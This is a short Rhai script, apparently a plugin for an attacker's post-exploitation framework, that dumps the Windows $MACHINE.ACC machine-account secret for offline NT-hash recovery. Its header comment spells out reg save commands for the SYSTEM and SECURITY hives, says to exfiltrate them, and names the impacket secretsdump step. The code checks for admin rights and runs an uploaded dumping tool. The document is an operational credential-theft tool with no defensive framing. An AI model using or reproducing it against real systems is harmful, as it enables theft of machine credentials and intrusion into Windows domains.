// cred_machine_acc.rhai - $MACHINE.ACC extractor for offline NT-hash recovery
//
// Reads the machine-account secret via LsaRetrievePrivateData and exports
// the raw blob. The returned blob is the key-wrapped form; exfil it
// together with mini-hives for the $MACHINE.ACC secret:
// reg save HKLM\SYSTEM\CurrentControlSet\Control\Lsa bk.hiv
// reg save HKLM\SECURITY\Policy pol.hiv
// reg save "HKLM\SECURITY\Policy\Secrets\$MACHINE.ACC" macc.hiv
// then run impacket secretsdump -system bk.hiv -security pol.hiv LOCAL
// (maccdump hives route) to get <HOST>$: NT hash.
//
// REQUIRES: admin (backup privileges). Usage: args[0] = on-host maccdump.exe.

if !internal_env("SystemRoot").contains("Windows") {
    return "ERROR: Windows-only extension";
}
if !internal_is_elevated() {
    return "ERROR: local admin required";
}
if args.len() < 1 || args[0] == "" {
    return "ERROR: pass the on-host path to maccdump.exe as arg0 (upload first)";
}
let tool = args[0];
if !internal_exists(tool) {
    return "ERROR: tool not found at " + tool;
}
let out = exec_os_timeout("\"" + tool + "\"", 60);
return "machine-acc blob (offline-decrypt with the three reg-save hives):\n" + out;
